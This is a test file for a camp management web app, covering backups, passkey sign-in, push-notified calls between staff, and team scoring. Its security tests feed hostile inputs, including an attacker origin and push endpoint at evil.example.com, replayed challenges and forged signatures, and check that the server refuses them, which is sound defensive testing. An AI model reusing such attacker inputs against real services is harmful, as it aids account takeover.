assert(['ActEntries','ActPublish'].every(t=>!book[t]||book[t].rows.slice(1).every(x=>x.every(c=>c===''||c==null))),'rehearsal activity results are cleared too');
r=post({action:'resetEventData',token:tA,pin:'482915',tabs:['Users','Bus']});assert(!r.success&&r.code==='NOTHING'&&book.Users.rows.length===usersBefore,'only the known record tabs can ever be cleared');
}

// ---- server health on the leader screen + nightly backup during the camp
{
for(const k of Object.keys(cache))delete cache[k];
const tA=post({action:'login',username:'Admin',password:'pw-12345'}).token, tL=post({action:'login',username:'lead',password:'p3-12345'}).token, tS=post({action:'login',username:'sup1',password:'p1-12345'}).token;
let h=post({action:'leaderAll',token:tL}).health;assert(h&&h.level==='ok'&&h.errors===0&&h.stuck.length===0,'health: all OK at first');
run("ACTIONS_.__boom=function(){ throw new Error('boom'); }");
for(let i=0;i<3;i++){const r=post({action:'__boom'});assert(!r.success&&r.error==='Server error','a crash answers «Server error» without details');}
h=post({action:'leaderAll',token:tL}).health;assert(h.errors===3&&h.level==='warn','3 server errors in 10 minutes -> orange');
for(let i=0;i<7;i++)post({action:'__boom'});
h=post({action:'leaderAll',token:tL}).health;assert(h.errors===10&&h.level==='bad','10 errors -> red');
let r=post({action:'roster',token:tS,pending:4,pendingMins:5});assert(r.success,'roster accepts the queue report');
h=post({action:'leaderAll',token:tL}).health;assert(h.stuck.length===1&&h.stuck[0].n===4&&h.stuck[0].mins===5&&h.stuck[0].bus==='1','a phone with records stuck for 5 min is shown (bus 1, 4 records)');
post({action:'roster',token:tS,pending:2,pendingMins:1});h=post({action:'leaderAll',token:tL}).health;assert(h.stuck.length===0,'a short wait (1 min) is normal: not shown');
post({action:'roster',token:tS,pending:0,pendingMins:0});h=post({action:'leaderAll',token:tL}).health;assert(h.stuck.length===0,'queue sent: the phone disappears from the list');
r=post({action:'leaderAll',token:tS});assert(!r.success||!r.health,'a bus supervisor does not get the server health');
run('SETUP_nightlyBackup()');run('SETUP_nightlyBackup()');
const trg=ctx.ScriptApp._t;assert(trg.length===1&&trg[0].getHandlerFunction()==='nightlyBackup'&&trg[0].o.h===2&&trg[0].o.d===1&&trg[0].o.z==='Asia/Muscat','one nightly trigger at 02:00 Muscat (running setup twice does not double it)');
run("setSetting_('CampStart','2099-01-01')");const nC=COPIES.length;
let b=run('nightlyBackup()');assert(b.skipped&&COPIES.length===nC,'outside the camp days: no backup');
run("setSetting_('CampStart','"+new Date(Date.now()+4*3600e3).toISOString().slice(0,10)+"')");
book.Photos.rows.push(['9999',new Date(),'x','data:image/jpeg;base64,'+'C'.repeat(500)]);
b=run('nightlyBackup()');assert(b.ok&&COPIES.length===nC+1&&/نسخة ليلية/.test(b.name),'during the camp: a full copy is saved');
assert(!COPIES[COPIES.length-1].book.Photos.rows.slice(1).some(x=>String(x[3]||'').length>0),'the nightly copy keeps no photos');
h=post({action:'leaderAll',token:tL}).health;assert(h.backup&&h.backup.ok&&h.backup.name===b.name,'the leader sees the last backup');
assert(book.AuditLog.rows.some(x=>x[2]==='NIGHTLY_BACKUP'),'audit: nightly backup');
copyFail=true;b=run('BACKUP_now()');copyFail=false;
h=post({action:'leaderAll',token:tL}).health;assert(!b.ok&&h.backup&&h.backup.ok===false,'a failed backup is reported to the leader');
run("setSetting_('CampStart','2026-12-30')");
}

// ---- server time for the load test page (only when asked)
{
const tA=post({action:'login',username:'Admin',password:'pw-12345'}).token;
let r=post({action:'roster',token:tA});assert(!('serverMs' in r),'normal requests carry no timing');
r=post({action:'roster',token:tA,timing:true});assert(typeof r.serverMs==='number'&&r.serverMs>=0,'timing:true -> the server says how long it worked');
}

// ---- face / fingerprint sign-in (passkeys): real P-256 keys and signatures made by Node's crypto (an independent implementation)
{
for(const k of Object.keys(cache))delete cache[k];
const b64u=b=>Buffer.from(b).toString('base64url'), sha=b=>crypto.createHash('sha256').update(Buffer.from(b)).digest();
const cbor=v=>{const hd=(mt,n)=>n<24?[mt<<5|n]:n<256?[mt<<5|24,n]:[mt<<5|25,n>>8,n&255];
  if(typeof v==='number')return v>=0?hd(0,v):hd(1,-1-v); if(typeof v==='string'){const b=[...Buffer.from(v)];return hd(3,b.length).concat(b);}
  if(v instanceof Map){let o=hd(5,v.size);for(const [k,x] of v)o=o.concat(cbor(k),cbor(x));return o;} const b=[...v];return hd(2,b.length).concat(b);};
const ORIGIN='https://camp.example.org', RP='camp.example.org';
const mkKey=()=>{const kp=crypto.generateKeyPairSync('ec',{namedCurve:'P-256'}),j=kp.publicKey.export({format:'jwk'});return {priv:kp.privateKey,x:Buffer.from(j.x,'base64url'),y:Buffer.from(j.y,'base64url'),id:crypto.randomBytes(16),count:0};};
const register=(token,key,o={})=>{const opt=post({action:'pkRegOptions',token});if(!opt.success)return opt;
  const cose=new Map([[1,2],[3,-7],[-1,1],[-2,key.x],[-3,key.y]]);
  const ad=Buffer.concat([sha(o.rp||RP),Buffer.from([o.flags===undefined?0x45:o.flags,0,0,0,0]),Buffer.alloc(16),Buffer.from([0,key.id.length]),key.id,Buffer.from(cbor(cose))]);
  const att=cbor(new Map([['fmt','none'],['attStmt',new Map()],['authData',ad]]));
  const cd=JSON.stringify({type:'webauthn.create',challenge:o.challenge||opt.challenge,origin:o.origin||ORIGIN});
  return post({action:'pkRegister',token,credId:b64u(key.id),clientDataJSON:b64u(Buffer.from(cd)),attestationObject:b64u(att),device:'test phone'});};
const login=(key,o={})=>{const opt=post({action:'pkLoginOptions'});key.count=o.count!==undefined?o.count:key.count+1;
  const cnt=Buffer.alloc(4);cnt.writeUInt32BE(key.count);
  const ad=Buffer.concat([sha(o.rp||RP),Buffer.from([o.flags===undefined?0x05:o.flags]),cnt]);
  const cd=Buffer.from(JSON.stringify({type:'webauthn.get',challenge:o.challenge||opt.challenge,origin:o.origin||ORIGIN}));
  const sig=crypto.sign('sha256',Buffer.concat([ad,sha(o.tamper?Buffer.from('x'):cd)]),(o.signer||key).priv);
  return {r:post({action:'pkLogin',credId:b64u(key.id),clientDataJSON:b64u(cd),authenticatorData:b64u(ad),signature:b64u(sig)}),challenge:opt.challenge};};
const tS=post({action:'login',username:'sup1',password:'p1-12345'}).token, tA=post({action:'login',username:'Admin',password:'pw-12345'}).token;
const K=mkKey();
let r=post({action:'pkRegOptions'});assert(!r.success,'enabling face sign-in needs a signed-in session');
r=register(tS,K,{flags:0x41});assert(!r.success&&r.code==='NO_USER_VERIFICATION','no Face ID / fingerprint check on the phone -> refused');
r=register(tS,K,{origin:'https://evil.example.com'});assert(!r.success&&(r.code==='BAD_RP'),'a key made for another site -> refused');
r=register(tS,K,{origin:'http://camp.example.org'});assert(!r.success&&r.code==='BAD_ORIGIN','plain http (not secure) -> refused');
r=register(tS,K);assert(r.success,'face sign-in enabled on this phone');
assert(book.Passkeys&&book.Passkeys.rows.length===2&&book.Passkeys.rows[1][1]==='sup1','the PUBLIC key is kept in tab Passkeys');
assert(!JSON.stringify(book.Passkeys.rows).includes(K.priv.export({format:'jwk'}).d),'the private key never reaches the server');
assert(book.AuditLog.rows.some(x=>x[2]==='PASSKEY_ADDED'&&x[3]==='sup1'),'audit: device added');
r=post({action:'pkRegOptions',token:tS});assert(r.exclude.length===1,'the phone is told the key already exists (no double)');
{const u=post({action:'login',username:'sup1',password:'p1-12345',wantPk:true}),n=post({action:'login',username:'sup1',password:'p1-12345'}),bad=post({action:'login',username:'sup1',password:'wrong',wantPk:true});
  assert(u.success&&u.pkReg&&u.pkReg.success&&u.pkReg.challenge&&u.pkReg.exclude.length===1,'login brings the face set-up with it when the phone asks');
  assert(n.success&&!n.pkReg,'not sent when not asked');assert(!bad.success&&!bad.pkReg,'never with a wrong password');}
let L=login(K);assert(L.r.success&&L.r.via==='passkey'&&L.r.token&&L.r.role!==undefined&&Array.isArray(L.r.permissions),'sign-in with the face: a normal session');
r=post({action:'roster',token:L.r.token});assert(r.success,'the session works like a password session');
r=post({action:'pkLogin',credId:b64u(K.id),clientDataJSON:'',authenticatorData:'',signature:''});assert(!r.success,'empty answer -> refused');
let L2=login(K,{challenge:L.challenge});assert(!L2.r.success&&L2.r.code==='BAD_CHALLENGE','a challenge is used once only (no replay)');
L2=login(K,{tamper:true});assert(!L2.r.success&&L2.r.code==='BAD_SIGNATURE','a wrong signature -> refused');
const K2=mkKey();L2=login(K,{signer:K2});assert(!L2.r.success&&L2.r.code==='BAD_SIGNATURE','signed by another phone -> refused');
L2=login(K,{origin:'https://evil.example.com'});assert(!L2.r.success&&L2.r.code==='BAD_ORIGIN','used from another site -> refused');
L2=login(K,{flags:0x01});assert(!L2.r.success&&L2.r.code==='NO_USER_VERIFICATION','without Face ID / fingerprint -> refused');
L2=login(K,{count:1});assert(!L2.r.success&&L2.r.code==='COUNTER','a copied key (counter going back) -> refused');
L2=login(K2);assert(!L2.r.success&&L2.r.code==='UNKNOWN_DEVICE','an unknown phone -> refused');
L=login(K,{count:50});assert(L.r.success,'next real sign-in works');
// ONE tap on iPhone: the phone makes the challenge itself ([1][its clock][random]): accepted once, only near the server time
const cch=(ms,mark=1)=>{const b=crypto.randomBytes(32);b[0]=mark;let t=ms;for(let i=8;i>=1;i--){b[i]=t%256;t=Math.floor(t/256);}return b64u(b);};
const C1=cch(Date.now()-20000);L=login(K,{count:60,challenge:C1});assert(L.r.success,'phone-made challenge (no server trip before Face ID): signed in');
L2=login(K,{count:61,challenge:C1});assert(!L2.r.success&&L2.r.code==='BAD_CHALLENGE','the same phone-made challenge twice -> refused (no replay)');
L2=login(K,{count:62,challenge:cch(Date.now()-11*60000)});assert(!L2.r.success&&L2.r.code==='BAD_CHALLENGE','a phone-made challenge 11 minutes old -> refused');
L2=login(K,{count:63,challenge:cch(Date.now()+11*60000)});assert(!L2.r.success&&L2.r.code==='BAD_CHALLENGE','one from the future (clock far ahead) -> refused');
L2=login(K,{count:64,challenge:cch(Date.now(),2)});assert(!L2.r.success&&L2.r.code==='BAD_CHALLENGE','an unknown kind of challenge -> refused');
L2=login(K,{count:65,challenge:b64u(crypto.randomBytes(16))});assert(!L2.r.success&&L2.r.code==='BAD_CHALLENGE','a made-up short challenge -> refused');
L=login(K,{count:66,challenge:cch(Date.now()+60000)});assert(L.r.success,'a phone clock one minute ahead still works');
post({action:'setUserActive',token:tA,targetUsername:'sup1',active:false});
L2=login(K,{count:71});assert(!L2.r.success&&L2.r.code==='DISABLED','a disabled account cannot sign in with the face either');
post({action:'setUserActive',token:tA,targetUsername:'sup1',active:true});
const iL=book.Users.rows[0].indexOf('LockedUntil'),ur=book.Users.rows.find(x=>x[0]==='sup1');ur[iL]=new Date(Date.now()+600000);for(const k of Object.keys(cache))if(/^users/.test(k))delete cache[k];
L2=login(K,{count:72});assert(!L2.r.success&&L2.r.code==='LOCKED','a locked account cannot sign in with the face either');
ur[iL]='';
r=post({action:'pkList',token:tS,targetUsername:'sup1'});assert(!r.success,'a supervisor cannot see the devices list');
r=post({action:'pkList',token:tA,targetUsername:'sup1'});assert(r.success&&r.devices.length===1&&r.devices[0].device==='test phone'&&r.devices[0].lastUsed,'the administration sees the device and its last use');
r=post({action:'pkRevoke',token:tA,targetUsername:'sup1',credId:r.devices[0].id});assert(r.success&&r.revoked===1,'the administration cancels the device');
L2=login(K,{count:60});assert(!L2.r.success&&L2.r.code==='UNKNOWN_DEVICE','a cancelled phone cannot sign in');
assert(book.AuditLog.rows.some(x=>x[2]==='PASSKEY_REVOKED'),'audit: device cancelled');
}

// ---- calls between supervisors and the leader + lock-screen notifications (Web Push without content)
{
for(const k of Object.keys(cache))delete cache[k];
const PUSHED=[]; ctx.UrlFetchApp.fetchAll=reqs=>reqs.map(q=>{PUSHED.push(q);return{getResponseCode:()=>/gone/.test(q.url)?410:201,getContentText:()=>''};});
const tS=post({action:'login',username:'sup1',password:'p1-12345'}).token, tL=post({action:'login',username:'lead',password:'p3-12345'}).token, tA=post({action:'login',username:'Admin',password:'pw-12345'}).token;
let r=post({action:'callSend',token:tS,to:'leader',reason:'xx'});assert(!r.success&&r.code==='BAD_REASON','a call needs one of the reasons');
r=post({action:'callSend',token:tS,to:'all',text:'hello all'});assert(!r.success&&r.code==='FORBIDDEN','a supervisor cannot call everybody');
r=post({action:'callSend',token:tL,to:'leader',reason:'lost'});assert(!r.success&&r.code==='FORBIDDEN','the leader screen alone cannot «call the leader»');
// the phone of sup1 and of the leader register for notifications
r=post({action:'pushSubscribe',token:tS,endpoint:'https://evil.example.com/x',device:'x'});assert(!r.success&&r.code==='BAD_ENDPOINT','only Apple / Google / Mozilla notification addresses are accepted');
const sS=post({action:'pushSubscribe',token:tS,endpoint:'https://fcm.googleapis.com/fcm/send/SUP1',device:'Android'});assert(sS.success&&sS.sk,'supervisor phone registered for notifications');
const sL=post({action:'pushSubscribe',token:tL,endpoint:'https://web.push.apple.com/LEAD',device:'iPhone'});assert(sL.success,'leader phone registered');
post({action:'pushSubscribe',token:tA,endpoint:'https://fcm.googleapis.com/fcm/send/gone-ADMIN',device:'old'});
assert(!JSON.stringify(book.PushSubs.rows).includes(sS.sk),'the phone secret itself is not stored (only its hash)');
r=post({action:'pushKey',token:tS});assert(r.success&&b64u_len(r.key)===65,'the notification public key (65 bytes)');
function b64u_len(k){return Buffer.from(k,'base64url').length;}
const VKEY=r.key;
// supervisor -> leader
r=post({action:'callSend',token:tS,to:'leader',reason:'lost'});assert(!r.success&&r.code==='BAD_REASON','the old reasons are gone: only «مساعدة عاجلة» or his own words');
r=post({action:'callSend',token:tS,to:'leader',text:' '});assert(!r.success&&r.code==='NO_TEXT','an empty message is refused');
let s1=post({action:'callSend',token:tS,to:'leader',reason:'help',text:'طالب من باص 1'});
assert(s1.success&&s1.call.reasonText.includes('مساعدة')&&s1.call.total>=2,'supervisor calls the leader (leader + admin receive it)');
assert(s1.pushed===1,'one lock-screen notification sent (the leader phone; the admin phone is gone)');
const q=PUSHED.find(x=>/LEAD/.test(x.url)); assert(q&&q.payload===''&&q.headers.TTL&&/^vapid t=/.test(q.headers.Authorization),'the notification carries NO content, only the signed authorisation');
{ const m=q.headers.Authorization.match(/^vapid t=([^,]+), k=(.+)$/), parts=m[1].split('.'), claims=JSON.parse(Buffer.from(parts[1],'base64url'));
  const pk=Buffer.from(m[2],'base64url'), pub=crypto.createPublicKey({key:{kty:'EC',crv:'P-256',x:pk.slice(1,33).toString('base64url'),y:pk.slice(33).toString('base64url')},format:'jwk'});
  const ok=crypto.verify('sha256',Buffer.from(parts[0]+'.'+parts[1]),{key:pub,dsaEncoding:'ieee-p1363'},Buffer.from(parts[2],'base64url'));
  assert(ok&&claims.aud==='https://web.push.apple.com'&&claims.exp>Date.now()/1000&&m[2]===VKEY,'the authorisation is a valid ES256 token (checked by Node crypto) for Apple'); }
assert(book.PushSubs.rows.find(x=>/gone-ADMIN/.test(x[0]))[6]===false,'a notification address the phone removed (410) is switched off');
r=post({action:'callSend',token:tS,to:'leader',reason:'help'});assert(!r.success&&r.code==='COOLDOWN'&&r.wait>50,'call again only after a minute (like the restaurant): '+r.error);
// the leader's phone wakes up: its background worker asks what it is
r=post({action:'pushPeek',endpoint:'https://web.push.apple.com/LEAD',sk:sL.sk});assert(r.success&&/نداء/.test(r.title)&&/مساعدة عاجلة — طالب من باص 1/.test(r.body)&&r.url==='leader.html','the woken phone reads the call with its secret');
r=post({action:'pushPeek',endpoint:'https://web.push.apple.com/LEAD',sk:'wrong'});assert(!r.success,'a wrong secret reads nothing');
r=post({action:'callsCheck',token:tL});assert(r.success&&r.incoming.length===1&&r.incoming[0].fromBus==='1'&&r.recent.length>=1,'the leader screen sees the call (bus 1)');
r=post({action:'callAck',token:tL,id:s1.call.id});assert(r.success&&r.call.seenCount===1,'the leader: «رأيته ✓»');
r=post({action:'callsCheck',token:tS});assert(r.mine[0].seenCount===1&&r.mine[0].seenNames.length===1&&r.cooldown>0,'the supervisor sees «the leader saw your call» and the countdown');
r=post({action:'callsCheck',token:tA});assert(r.incoming.length===0,'once a leader saw it, it leaves the other leaders screens');
// leader -> bus 1 / everybody
let L1=post({action:'callSend',token:tL,to:'bus:1',text:'تجمّعوا عند البوابة'});assert(L1.success&&L1.call.total>=1,'the leader calls bus 1');
r=post({action:'callsCheck',token:tS});assert(r.incoming.some(x=>x.id===L1.call.id&&x.text==='تجمّعوا عند البوابة'),'the bus-1 supervisor receives it');
const tS2=post({action:'login',username:'sup2',password:'p2-12345'}).token;
r=post({action:'callsCheck',token:tS2});assert(!r.incoming.some(x=>x.id===L1.call.id),'another bus does not receive it');
r=post({action:'pushPeek',endpoint:'https://fcm.googleapis.com/fcm/send/SUP1',sk:sS.sk});assert(r.success&&r.title.includes('القائد')&&r.body==='تجمّعوا عند البوابة'&&r.url==='supervisor.html','the supervisor phone, woken, shows the leader text');
r=post({action:'callAck',token:tS2,id:L1.call.id});assert(!r.success,'only a receiver can mark it seen');
post({action:'callAck',token:tS,id:L1.call.id});
r=post({action:'callsCheck',token:tL});assert(r.mine.find(x=>x.id===L1.call.id).seenCount===1&&r.mine.find(x=>x.id===L1.call.id).notSeen.length===L1.call.total-1,'the leader sees who received it and who did not');
let A1=post({action:'callSend',token:tL,to:'all',text:'اجتماع المشرفين بعد ١٠ دقائق'});assert(!A1.success&&A1.code==='COOLDOWN','the leader also waits a few seconds between calls');
delete cache['callcdt_lead'];A1=post({action:'callSend',token:tL,to:'all',text:'اجتماع المشرفين بعد ١٠ دقائق'});assert(A1.success&&A1.call.total>=3,'the leader calls every supervisor');
// the short memory is lost: everything comes back from tab «Calls»
delete cache['calls_v1'];r=post({action:'callsCheck',token:tS});assert(r.mine[0].seenCount===1&&r.incoming.some(x=>x.id===A1.call.id)&&!r.incoming.some(x=>x.id===L1.call.id),'after a server restart the calls and their «seen» come back from the tab');
assert(book.AuditLog.rows.some(x=>x[2]==='CALL_SENT'),'audit: calls');
// the supervisor writes his own message (its own short wait, apart from the urgent button)
let m1=post({action:'callSend',token:tS,to:'leader',text:'نحتاج ماء في الباص'});assert(m1.success&&m1.call.text==='نحتاج ماء في الباص'&&!m1.call.reason&&m1.cooldown===15,'a written message to the leader (15 s wait, the urgent minute is separate)');
r=post({action:'callSend',token:tS,to:'leader',text:'ثانية'});assert(!r.success&&r.code==='COOLDOWN'&&r.wait<=15,'the next message waits 15 s');
// the committee head: nobody has «callsin» yet
r=post({action:'callsCheck',token:tS});assert(r.success&&r.hasHead===false&&r.cooldownText>0,'no committee head yet: the supervisor screen does not offer him');
delete cache['callcdt_sup1'];r=post({action:'callSend',token:tS,to:'head',text:'سؤال'});assert(!r.success&&r.code==='NO_RECIPIENT','to the head while none is set: refused with a clear message');
r=post({action:'updateUserAccess',token:tA,targetUsername:'sup2',permissions:['checkin','callsin'],committees:[]});assert(r.success,'administration gives sup2 «callsin»: '+(r.error||''));
r=post({action:'callsCheck',token:tS});assert(r.hasHead===true,'once the administration gives «callsin», the supervisors can choose «رئيس اللجنة»');
delete cache['callcdt_sup1'];let h1=post({action:'callSend',token:tS,to:'head',text:'أحتاج بديلًا لساعة'});assert(h1.success&&h1.call.total===1,'the call goes to the committee head only');
const tS2b=post({action:'login',username:'sup2',password:'p2-12345'}).token;
r=post({action:'callsCheck',token:tS2b});const hin=r.incoming.find(x=>x.id===h1.call.id);assert(hin&&hin.text==='أحتاج بديلًا لساعة'&&'fromPhone' in hin,'the head receives it (with the caller phone to call back)');
r=post({action:'callsCheck',token:tL});assert(!r.incoming.some(x=>x.id===h1.call.id),'the leader does not receive a call meant for the head');
r=post({action:'callAck',token:tS2b,id:h1.call.id});r=post({action:'callsCheck',token:tS});assert(r.mine.find(x=>x.id===h1.call.id).seenCount===1,'the supervisor sees «the head saw your call»');
}
// ---- staff activity (who is online, what they did last)
{
for(const k of Object.keys(cache))if(/^users|^staff_act/.test(k))delete cache[k];
const tA=post({action:'login',username:'Admin',password:'pw-12345'}).token, tS=post({action:'login',username:'sup1',password:'p1-12345'}).token;
let r=post({action:'staffActivity',token:tS});assert(!r.success,'staff activity is not for everyone');
r=post({action:'staffActivity',token:tA});assert(r.success&&r.users.length>=3&&r.counts.total===r.users.length,'staff activity lists the active staff (not the admins)');
assert(!r.users.some(u=>u.username==='Admin'),'administrators are not in the list');
const s1=r.users.find(u=>u.username==='sup1');assert(s1&&s1.status==='online'&&s1.ageMin<=1,'sup1 just signed in -> online now');
assert(r.users.find(u=>u.status==='never')&&r.counts.never>=1,'someone who never signed in is marked');
// a scan by sup1 today shows as his last action and counts
const st1=(book.Bus.rows.find(x=>x[2]==='1'||x[3]==='1')||[]);
book.Scans.rows.push([new Date(),'S-ACT-1','board','1','sup1','num','cid-act-1','','']);
delete cache['staff_act'];r=post({action:'staffActivity',token:tA});const s2=r.users.find(u=>u.username==='sup1');
assert(s2.today>=1&&s2.lastAction==='سجّل صعود طالب','his scan counts today and is his last action: '+s2.lastAction);
const dump=JSON.stringify(r);assert(!/S-ACT-1/.test(dump)&&!dump.includes('Medical'),'no student id or medical data in the answer');
// idle: last seen 3 hours ago
const iL=book.Users.rows[0].indexOf('LastActivityAt'),iG=book.Users.rows[0].indexOf('LastLogin'),ur=book.Users.rows.find(x=>x[0]==='sup2');
ur[iL]=new Date(Date.now()-3*3600000);ur[iG]=new Date(Date.now()-3*3600000);for(const k of Object.keys(cache))if(/^users|^staff_act/.test(k))delete cache[k];
r=post({action:'staffActivity',token:tA});assert(r.users.find(u=>u.username==='sup2').status==='idle','seen 3 hours ago -> idle');
}
// ---- activities: supervisor enters -> head reviews and publishes -> big screen
{
for(const k of Object.keys(cache))if(/^users|^evt_|^act_|^settings/.test(k))delete cache[k];
const tA=post({action:'login',username:'Admin',password:'pw-12345'}).token;
post({action:'createUser',token:tA,username:'sport1',password:'sp-12345',fullName:'مشرف رياضي',role:'supervisor',permissions:['actenter'],committees:['C08']});
post({action:'createUser',token:tA,username:'cult1',password:'cu-12345',fullName:'مشرف ثقافي',role:'supervisor',permissions:['actenter'],committees:['C07']});
post({action:'createUser',token:tA,username:'acthead',password:'ah-12345',fullName:'رئيس الفعاليات',role:'supervisor',permissions:['actpublish'],committees:[]});
const tSp=post({action:'login',username:'sport1',password:'sp-12345'}).token,tCu=post({action:'login',username:'cult1',password:'cu-12345'}).token,tH=post({action:'login',username:'acthead',password:'ah-12345'}).token,tD=post({action:'login',username:'doc',password:'p7-12345'}).token;
let r=post({action:'actConfig',token:tD});assert(!r.success,'without the activities permission: nothing');
// default teams: the numbers of the camp report with their cap colours
{const c=post({action:'actConfig',token:tH});assert(c.teams['7-9']['أ'].join()==='01,02,03,04,05,06'&&c.teams['7-9']['ب'][0]==='07'&&c.teams['10-11']['أ'].length===7&&c.caps['10-11']['01'][2]==='جبل شمس'&&c.caps['7-9']['07'][2]==='الحياء'&&c.caps['7-9']['11'][0]==='أحمر'&&c.caps['10-11']['05'][0]==='برتقالي','teams by number and cap colour');
const t=post({action:'actTotals',token:tH}).totals['7-9'];assert(t.length===12&&t.every(x=>x.cap&&x.label===x.team),'the ranking shows the number and colour');}
// every team of the students register, in every screen: the server's names and cap colours = the pages' (ui.js), 14 + 12 + 7 = 33
{const U={document:{readyState:'loading',addEventListener(){}},navigator:{},localStorage:{getItem(){return null;}},sessionStorage:{getItem(){return null;}},location:{}},uis=fs.readFileSync(__dirname+'/../ui.js','utf8');
const caps=eval('('+uis.match(/TEAM_CAPS_ = (\{[^}]+\})/)[1]+')'),names=eval('('+uis.match(/TEAM_NAMES_ = (\{[^}]+\})/)[1]+')'),code={LG:'lg',MA:'mar',RB:'roy',NB:'navy',LB:'lb',BO:'bor',BK:'blk',KH:'kha',DG:'dg',LY:'lem',RD:'red',GR:'gray',OR:'or',SB:'sky',LN:'lgr',YE:'yel'},pl=x=>x.replace(/[\u064b-\u0652]/g,'');
const got=run('({n:ACT_NAMES_,c:ACT_CAPS_BY_CAT_,t:ACT_TEAMS_DEFAULT_})');let n=0;for(const k of ['4-6','7-9','10-11']){const w=names[k].split('|');n+=w.length;assert(w.map(pl).join()===got.n[k].map(pl).join()&&caps[k].split(' ').slice(0,w.length).map(x=>code[x]).join()===got.c[k].join()&&Object.values(got.t[k]).flat().length===w.length,'teams '+k+': same names, colours and count on the server and the pages');}assert(n===33,'33 teams');
const c=post({action:'actConfig',token:tH}),g=id=>c.activities.find(a=>a.id===id).cats.join();assert(g('x-tent-thu')==='7-9,10-11'&&g('x-tent-fri')==='4-6,7-9,10-11'&&g('racket')==='7-9'&&g('x-fence')==='7-9,10-11','grades 4-6: tents from Friday, no competitions');
const sv=(act)=>post({action:'tentSave',token:tH,activity:act,cat:'4-6',grp:'أ',team:'14',scores:[5,5,4,4,4],clientId:'k46'+act});assert(!sv('x-tent-thu').success&&sv('x-tent-fri').total===22,'4-6: refused on Thursday, saved on Friday');
const T=post({action:'actTotals',token:tH}).totals['4-6'];assert(T.length===14&&T[0].cap[2]==='المؤمّل'&&T[0].score===22,'4-6 totals');
assert(!post({action:'marketState',token:tH}).groups.some(x=>x.cat==='4-6'),'the market stays for 7-11');
assert(run('actCatCell_')(new Date(Date.UTC(2026,3,5,20)))==='4-6'&&run('actCatCell_')(new Date(Date.UTC(2026,5,3,20)))==='4-6','4-6 turned into a date is read back');
{const del=()=>post({action:'tentDelete',token:tH,activity:'x-tent-fri',cat:'4-6',grp:'أ',team:'14'}),tot=()=>post({action:'actTotals',token:tH}).totals['4-6'].find(x=>x.team==='14').score;
assert(sv('x-tent-fri').success&&tot()===22,'saved again');const d=del();assert(d.success&&d.removed===1&&tot()===0&&!post({action:'tentState',token:tH}).done['x-tent-fri|4-6|أ|14'],'tent evaluation deleted: off the total and the screen');assert(del().removed===0&&book.ActEntries.rows.some(r=>r.includes('void')),'deleting twice is harmless, the row stays as void');}
const E=book.ActEntries.rows,P=book.ActPublish.rows;E.length-=1;P.length-=2;for(const k of Object.keys(cache))if(/^act_/.test(k))delete cache[k];}
book.Settings.rows.push(['ActTeams',JSON.stringify({'7-9':{'أ':['A','B','C','D','E','F'],'ب':['A','B','C','D','E','F']},'10-11':{'أ':['A','B','C','D','E','F','G','H']}})]);for(const k of Object.keys(cache))if(/^settings|^act_/.test(k))delete cache[k]; // the rest uses letter teams
// the default list = the participants' guide + the extra points
r=post({action:'actConfig',token:tH});assert(r.activities.filter(a=>!a.bonus&&a.cats[0]==='7-9').length===10&&r.activities.filter(a=>!a.bonus&&a.cats[0]==='10-11').length===5&&r.activities.filter(a=>a.bonus).length===9,'guide: 10 activities for 7-9, 5 for 10-11, 9 kinds of extra points');
{const V=(act,t,v,note)=>post({action:'actAdd',token:tH,activity:act,cat:'10-11',grp:'أ',data:{team:t,value:v,note}}),tot=()=>post({action:'actTotals',token:tH}).totals['10-11'];
V('bowling','A',30);V('bowling','B',20);
post({action:'createUser',token:tA,username:'tent1',password:'te-12345',fullName:'كشفي',role:'supervisor',permissions:['tenteval'],committees:[]});
const tT=post({action:'login',username:'tent1',password:'te-12345'}).token,E=(team,scores,c,tk)=>post({action:'tentSave',token:tk||tT,activity:'x-tent-thu',cat:'10-11',grp:'أ',team,scores,clientId:c});
let ts=post({action:'tentState',token:tT});assert(ts.success&&ts.days.length===3&&ts.criteria.length===5&&ts.groups.length===3&&ts.groups[2].teams.length===8&&ts.days[0].cats.join()==='7-9,10-11'&&ts.days[1].cats.join()==='4-6,7-9,10-11','tents: 3 days, 5 criteria, all the teams');
assert(E('B',[5,5,5,5],'e0').code==='INCOMPLETE'&&E('B',[5,5,5,5,9],'e0').code==='INCOMPLETE'&&!E('Z',[5,5,5,5,5],'e0').success,'every criterion needs a grade 1-5');
assert(E('B',[4,4,4,4,4],'e1').total===20&&E('B',[4,4,4,4,4],'e1').repeated&&E('H',[1,1,1,1,1],'e2').total===5,'graded, a resend counts once');
assert(tot().find(x=>x.team==='B').score===445&&tot().find(x=>x.team==='H').bonus===5,'the grade counts at once, without publishing');
assert(E('B',[5,5,5,5,5],'e3').total===25&&post({action:'tentState',token:tT}).done['x-tent-thu|10-11|أ|B'].total===25,'grading again replaces the first');
assert(!post({action:'actConfig',token:tT}).success&&!E('B',[1,1,1,1,1],'e4',tSp).success&&!post({action:'actAdd',token:tSp,activity:'x-tent-thu',cat:'10-11',grp:'أ',data:{team:'B',value:3}}).success,'the scout grades tents only; an activities supervisor does not grade tents');
{const hs=post({action:'actState',token:tH,activity:'x-tent-thu',cat:'10-11',grp:'أ'});assert(hs.success&&hs.entries[0].data.scores.length===5,'the head sees the grades');
assert(V('x-tent-thu','H',9).success&&tot().find(x=>x.team==='H').bonus===9,'the head corrects a grade: counts at once');}
let t=tot();assert(t.find(x=>x.team==='A').score===500&&t.find(x=>x.team==='B').score===450&&t.find(x=>x.team==='B').bonus===25,'the extra points are added as they are: 85x5+25');
assert(!V('x-other','A',5).success,'other points need a reason');V('x-other','A',5,'مساعدة');V('x-other','A',-15,'تأخر');
t=tot();assert(t.find(x=>x.team==='A').bonus===-10&&t.find(x=>x.team==='A').score===490,'other points add up, a deduction too');
const sc=post({action:'actConfig',token:tSp}).activities;assert(sc.some(a=>a.id==='x-fence')&&!sc.some(a=>a.id==='x-tent-thu')&&sc.some(a=>a.id==='x-line-thu')&&sc.some(a=>a.id==='racket')&&!sc.some(a=>a.id==='bowling'),'sports: his activities and the extra points, not the tents');
book.ActEntries.rows.length=1;book.ActPublish.rows.length=1;}
book.Settings.rows.push(['ActList',JSON.stringify(require('./act_types_list'))]);for(const k of Object.keys(cache))if(/^settings|^act_/.test(k))delete cache[k]; // the rest tests the three entry types
r=post({action:'actConfig',token:tSp});assert(r.success&&r.activities.every(a=>a.com==='sports')&&r.activities.length===5&&!r.canPublish,'the sports supervisor sees the 5 sports activities only');
